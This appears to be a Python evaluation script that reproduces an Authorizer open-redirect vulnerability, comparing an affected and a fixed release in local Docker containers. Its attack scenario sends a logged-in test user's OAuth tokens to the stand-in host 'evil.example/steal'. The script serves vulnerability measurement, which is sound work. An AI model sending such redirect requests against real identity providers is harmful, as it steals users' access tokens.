"""I12 Authorizer CVE-2026-54072 (GHSA-h29v-hj44-q8cv, PREDICTIONS-IDP.md): /authorize does not check redirect_uri
against AllowedOrigins; for response_type=token/id_token the tokens are appended to the attacker's URL (302) for a
logged-in browser. The advisory names only the Go pseudo-version of bd3f5baf (2026-04-09; first tag containing it
2.2.1, previous tag 2.2.1-rc.2), but the code that adds the check to /authorize is b4ac2f3f ("fix: prevent open
redirect in redirect_uri validation", #542, 2026-04-03), first released in 2.1.0; 2.1.0, 2.2.0 and 2.2.1-rc.2
already contain it. Measured releases: 2.0.1 (affected, last tag without b4ac2f3f) and 2.1.0 (fixed). Images
lakhansamani/authorizer:<tag> (the image the README names), run unchanged, one container per run, SQLite in the
container.

Deployment: client_id/secret given by flags, --allowed-origins=http://localhost:5114 (the registered Client; the
model's registered redirect URI is http://localhost:5114/cb). The browser (UA proxy) signs a test user up through
/graphql (outside the model; signup logs the user in), then opens /authorize with response_type=token,
response_mode=query:
- conforming: redirect_uri = the registered http://localhost:5114/cb;
- attack: redirect_uri = http://evil.example/steal (the advisory's request).
Predicted requirement I1 (model reference-oidc-idp-authz.json).

Adaptation (same on both releases): the session cookie is Secure, SameSite=None, Domain=localhost and the test talks
plain HTTP, so the scripted browser copies cookies into a Cookie header (cookie_hook) instead of the cookie jar;
Authorizer rotates the session cookie at every /authorize, the hook keeps the latest one. Test values only.
Usage: MSC_DEV=1 JAR=<v3 jar> UA_PORT=8095 CLIENT_PORT=8096 python3 evaluation/authorizer_eval.py [--smoke]"""
import os, subprocess, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import idp_runner as R
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..')); import msc_test_env as T   # MSC_TEST_PASSWORD, MSC_TEST_SECRET
from tinyauth_eval import Container, cookie_hook

SLUG = 'authorizer-54072'
PORT = 5115; AS = f'localhost:{PORT}'; BASE = f'http://{AS}'
RELEASES = ['2.0.1', '2.1.0']
IMAGE = 'lakhansamani/authorizer:'
CLIENT_ID, CLIENT_SECRET = 'msc-authorizer-client', T.secret()
REDIRECT = 'http://localhost:5114/cb'; EVIL = 'http://evil.example/steal'
EMAIL, PASSWORD = 'tester@example.test', T.password()


def start(rel):
    def f(d):
        name = 'msc-idp-i12-authorizer'
        subprocess.run(['docker', 'rm', '-f', name], capture_output=True)
        subprocess.run(['docker', 'run', '-d', '--name', name, '-u', 'root', '-p', f'127.0.0.1:{PORT}:8080', IMAGE + rel,
                        '--database-type=sqlite', '--database-url=/tmp/data.db', f'--client-id={CLIENT_ID}',
                        f'--client-secret={CLIENT_SECRET}', f'--admin-secret={T.secret()}-admin', '--jwt-type=HS256',
                        f'--jwt-secret={T.secret()}-jwt', '--allowed-origins=http://localhost:5114', '--env=development'],
                       capture_output=True, check=True)
        return Container(name, d)
    return f


def scenario(sc):
    def f():
        b = R.browser(); b._own = {AS}; cookie_hook(b)
        q = 'mutation{signup(params:{email:"%s",password:"%s",confirm_password:"%s"}){message}}' % (EMAIL, PASSWORD, PASSWORD)
        r = b.post(BASE + '/graphql', json={'query': q}, headers={'Origin': 'http://localhost:5114'}, timeout=30)   # outside the model
        if 'Cookie' not in b.headers: return {'summary': f'signup failed {r.status_code} {r.text[:120]}'}
        p = {'response_type': 'token', 'client_id': CLIENT_ID, 'redirect_uri': REDIRECT if sc == 'conforming' else EVIL,
             'scope': 'openid profile email', 'state': 's-' + sc, 'response_mode': 'query'}
        hops = R.follow(b, BASE + '/authorize?' + R.urllib.parse.urlencode(p), {'localhost:5114', 'evil.example'})
        last = hops[-1]; loc = last[2] or ''
        target = loc.split('?')[0].split('#')[0]
        summ = f'{last[0]}' + (f' -> {target}' if loc else '') + (' with access_token' if 'access_token=' in loc else '') + \
               (' with id_token' if 'id_token=' in loc else '') + (' with error' if 'error=' in loc else '')
        return {'hops': [(s, u, (l or '')[:120]) for s, u, l in hops], 'summary': summ}
    return f


if __name__ == '__main__':
    reps = 1 if '--smoke' in sys.argv else R.REPS
    names = []
    cfg = R.logger_config(SLUG, AS, {'/authorize': ['GET'], '/graphql': ['POST']}, 'localhost:5114', {'/cb': ['GET']},
                          [{'label': 'AuthRequest', 'generic': 'Request', 'path': '/authorize'}])
    for rel in RELEASES:
        for sc in ('conforming', 'attack'):
            for k in range(1, reps + 1):
                R.run(f'{SLUG}-{rel}-{sc}-{k}', cfg, start(rel), BASE + '/healthz', scenario(sc), names)
    m = R.model(SLUG, 'reference-oidc-idp-authz.json', {'C1': [REDIRECT], 'I1': [REDIRECT], 'I4': ['openid', 'profile', 'email']})
    R.summarize(SLUG, RELEASES, ['conforming', 'attack'], m, 'I1', 'attack', names)
